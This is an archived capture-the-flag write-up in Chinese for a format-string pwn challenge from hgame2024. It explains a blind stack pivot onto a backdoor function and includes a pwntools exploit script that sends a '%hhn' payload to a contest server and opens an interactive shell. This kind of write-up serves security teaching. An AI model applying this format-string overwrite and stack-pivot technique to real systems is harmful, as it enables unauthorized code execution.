---
title: hgame2024 week1 - ezfmt string
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/02/05/W1_ezfmtString
published_at: '2024-02-05'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- 1-digit guess
- fmt-string
- stack pivot
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:00df6a0309d6f4765bf38c7a1c8515c8c8ceb6a1a53b6ae7f942cb6babbf7272
---

> **原文标题**：hgame2024 week1 - ezfmt string
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/02/05/W1_ezfmtString>
> **发布日期**：2024-02-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x64 |
| RELRO | Partial |
| Canary | on |
| NX | on |
| PIE | off |
| strip | no |

## 解题思路

考察格式化字符串却不给libc，说明要找共通之处，先patch一下2.31，发现依赖更高版本，
遂尝试2.35，两者不变的地方在于靠近rbp的位置有一个指向rbp的指针，并且binary中还有一个后门函数。
如果直接把后门函数写到retAddr上，那么会因为栈无法对齐而SIGSEGV，于是可以修改rbp，打栈迁移，
把栈迁移到输入的后门函数地址的下方，这样在main函数返回时就会执行之；不过输入前没有输出，
栈迁移到哪里是盲打的，只有1/16的概率能够命中

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']

def payload(lo:int, rbp:int=0x58):
    global sh
    if lo:
        sh = process('./fmt')
        if lo & 0b10:
            gdb.attach(sh)
    else:
        sh = remote('47.100.137.175', 32034)
    elf = ELF('./fmt')
    sysAddr = elf.symbols['sys']

    if lo & 0b100:
        byte = int(input('input known addr of rbp( & 0xff ):'), 16) # 输入sysAddr - 8的最后一字节以准确命中
    else:
        byte = rbp

    # payload, stack pivot to &sysAddr
    sh.sendline(f'%{byte}c%18$hhn'.ljust(0x10).encode() + p64(sysAddr)) # <- sysAddr is here

    sh.clean(0.5) # have a clean shell
    sh.interactive()
```
